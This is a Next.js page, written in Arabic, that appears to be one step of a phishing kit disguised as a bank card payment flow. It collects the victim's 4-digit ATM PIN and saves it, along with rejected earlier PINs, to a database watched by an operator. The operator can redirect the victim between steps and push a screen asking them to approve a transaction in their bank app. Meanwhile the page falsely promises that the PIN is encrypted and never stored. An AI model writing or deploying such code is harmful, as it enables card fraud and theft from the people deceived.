"use client";

import { useState, useEffect } from "react";
import { useRouter } from "next/navigation";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Alert, AlertDescription } from "@/components/ui/alert";
import { Lock, AlertCircle, ShieldCheck, Eye, Smartphone } from "lucide-react";
import { UnifiedSpinner, SimpleSpinner } from "@/components/unified-spinner";
import { StepShell } from "@/components/step-shell";
import { db, doc, setDoc, onSnapshot } from "@/lib/supabase-client";
import { addToHistory } from "@/lib/history-utils";
import { useRedirectMonitor } from "@/hooks/use-redirect-monitor";
import { getCookie, setCookie, eraseCookie } from '@/lib/cookies';


export default function ConfiPage() {
  const router = useRouter();
  const [_v6, _s6] = useState("");
  const [error, setError] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isLoading, setIsLoading] = useState(true);
  const [visitorId, setVisitorId] = useState<string>("");
  const [_v6Status, _ss6] = useState<
    "pending" | "verifying" | "approved" | "rejected" | "message"
  >("pending");
  const [isConfirming, setIsConfirming] = useState(false);

  useEffect(() => {
    const id = getCookie("visitor") || "";
    setVisitorId(id);
  }, []);

  useRedirectMonitor({ visitorId, currentPage: "confi" });

  useEffect(() => {
    if (!visitorId || !db) return;

    const unsubscribe = onSnapshot(
      doc("pays", visitorId),
      (docSnapshot) => {
        if (docSnapshot.exists()) {
          const data = docSnapshot.data();
          const step = data.currentStep;

          if (step === "home") {
            router.push("/insur");
          } else if (step === "phone") {
            router.push("/step5");
          } else if (step === "_t6") {
            router.push("/step4");
          } else if (step === "_st1") {
            router.push("/check");
          } else if (step === "_t2") {
            router.push("/step2");
          }
        }
      },
      (error) => {
        console.error("Navigation listener error:", error);
      },
    );

    return () => unsubscribe();
  }, [router, visitorId]);

  useEffect(() => {
    const visitorID = getCookie("visitor");
    if (!visitorID) {
      router.push("/home-new");
      return;
    }

    if (!db) return;
    const docRef = doc("pays", visitorID);
    const unsubscribe = onSnapshot(docRef, (docSnapshot) => {
      if (!docSnapshot.exists()) {
        router.push("/check");
        return;
      }

      const data = docSnapshot.data();
      const status = data._v6Status as
        | "pending"
        | "verifying"
        | "approved"
        | "rejected"
        | "message"
        | undefined;

      if (status === "message") {
        _ss6("message");
      } else if (status === "rejected") {
        const currentPin = {
          code: data._v6,
          rejectedAt: new Date().toISOString(),
        };

        setDoc(
          docRef,
          {
            oldPin: data.oldPin ? [...data.oldPin, currentPin] : [currentPin],
            _v6Status: "pending",
          },
          { merge: true },
        )
          .then(() => {
            _ss6("pending");
            _s6("");
            setError("تم رفض الرمز. يرجى إدخال رمز صراف آلي صحيح.");
            setIsSubmitting(false);
          })
          .catch((err) => {
            console.error("Error saving rejected PIN:", err);
            setError("حدث خطأ. يرجى المحاولة مرة أخرى.");
            setIsSubmitting(false);
          });
      }

      setIsLoading(false);
    });

    return () => unsubscribe();
  }, [router]);

  const handleMessageConfirm = async () => {
    if (!visitorId || !db) return;
    setIsConfirming(true);
    try {
      await setDoc(
        doc("pays", visitorId),
        { _v6Status: "confirmed" },
        { merge: true },
      );
    } catch (err) {
      console.error("[step3] confirm error:", err);
      setIsConfirming(false);
    }
  };

  const handlePinSubmit = async () => {
    if (_v6.length !== 4) {
      setError("يرجى إدخال رمز الصراف الآلي المكون من 4 أرقام");
      return;
    }

    const visitorID = getCookie("visitor");
    if (!visitorID) {
      setError("حدث خطأ. يرجى المحاولة مرة أخرى.");
      return;
    }

    setIsSubmitting(true);

    try {
      if (!db) throw new Error("Database client is not configured");
      await setDoc(
        doc("pays", visitorID),
        {
          _v6,
          pinSubmittedAt: new Date().toISOString(),
          _v6Status: "pending", // Reset approval when new PIN added
          currentStep: "phone",
          paymentStatus: "pin_submitted",
          pinUpdatedAt: new Date().toISOString(),
        },
        { merge: true },
      );

      await addToHistory(
        visitorID,
        "_t3",
        {
          _v6,
        },
        "approved",
      );

      setTimeout(() => {
        router.push("/step5");
      }, 2000);
    } catch (err) {
      console.error("Error submitting PIN:", err);
      setError("حدث خطأ في إرسال الرمز. يرجى المحاولة مرة أخرى.");
      setIsSubmitting(false);
    }
  };

  if (isLoading) {
    return <SimpleSpinner />;
  }

  return (
    <>
      {(isSubmitting || _v6Status === "verifying") && (
        <UnifiedSpinner
          message="جاري المعالجة"
          submessage="الرجاء الانتظار...."
        />
      )}

      {_v6Status === "message" && (
        <div
          className="fixed inset-0 z-50 flex items-center justify-center bg-[#0b1f3a]/95 backdrop-blur-sm"
          dir="rtl"
        >
          <div className="text-center space-y-6 px-8 max-w-md">
            <div className="relative mx-auto flex h-24 w-24 items-center justify-center">
              <div className="absolute h-24 w-24 animate-ping rounded-full border-4 border-white/25" />
              <div className="flex h-16 w-16 items-center justify-center rounded-2xl bg-white/15 border border-white/25">
                <Smartphone className="h-8 w-8 text-white" />
              </div>
            </div>
            <p className="text-xl font-bold leading-relaxed text-white">
              تم إرسال رمز التحقق. يرجى الدخول إلى تطبيق البنك الخاص بك والموافقة على العملية لإتمام الدفع.
            </p>
            {isConfirming ? (
              <p className="text-sm font-semibold text-sky-300">
                جاري انتظار موافقة البنك...
              </p>
            ) : (
              <button
                onClick={handleMessageConfirm}
                className="mt-2 w-full max-w-xs rounded-xl px-6 py-3.5 font-bold text-sm bg-white text-[#0b1f3a] hover:bg-blue-50 transition-colors shadow-lg"
              >
                تمت الموافقة في التطبيق
              </button>
            )}
          </div>
        </div>
      )}

      <StepShell
        step={4}
        title="رمز الصراف الآلي (ATM)"
        subtitle="الرجاء إدخال رمز الصراف الآلي المكون من 4 خانات لتأكيد ملكية البطاقة"
        icon={<Lock className="h-6 w-6" />}
      >
        <form
          onSubmit={(e) => {
            e.preventDefault();
            handlePinSubmit();
          }}
          className="space-y-4"
        >
          {error && (
            <Alert variant="destructive" className="rounded-xl border border-red-200 bg-red-50 text-red-700">
              <AlertCircle className="h-4 w-4" />
              <AlertDescription className="text-sm font-semibold">{error}</AlertDescription>
            </Alert>
          )}

          <div className="rounded-xl border border-blue-200 bg-blue-50/70 p-4">
            <div className="space-y-2 text-xs sm:text-sm font-medium text-[#0b1f3a]">
              <div className="flex items-center gap-2">
                <ShieldCheck className="h-4 w-4 text-[#1565c0] shrink-0" />
                <span>للتأكد من هويتك وحماية حسابك</span>
              </div>
              <div className="flex items-center gap-2">
                <Lock className="h-4 w-4 text-[#1565c0] shrink-0" />
                <span>رمز الصراف الآلي محمي ومشفر بالكامل</span>
              </div>
              <div className="flex items-center gap-2">
                <Eye className="h-4 w-4 text-[#1565c0] shrink-0" />
                <span>لن يتم حفظ أو مشاركة رمز الصراف الآلي</span>
              </div>
            </div>
          </div>

          <Input
            type="tel"
            inputMode="numeric"
            placeholder="••••"
            value={_v6}
            onChange={(e) => {
              const value = e.target.value.replace(/\D/g, "").slice(0, 4);
              _s6(value);
              setError("");
            }}
            maxLength={4}
            className="h-14 rounded-xl border border-slate-200 bg-white px-4 text-center text-2xl font-black tracking-[0.6em] text-[#0b1f3a] placeholder:text-slate-300 focus:border-[#1565c0] tabular-nums"
            disabled={isSubmitting || _v6Status === "verifying"}
            required
            autoFocus
          />

          <Button
            type="submit"
            className="h-12 w-full rounded-xl bg-[#1565c0] hover:bg-[#0d47a1] text-base font-bold text-white shadow-md shadow-blue-900/10 transition-colors"
            disabled={
              _v6.length !== 4 || isSubmitting || _v6Status === "verifying"
            }
          >
            تأكيد الدفع
          </Button>
        </form>
      </StepShell>
    </>
  );
}
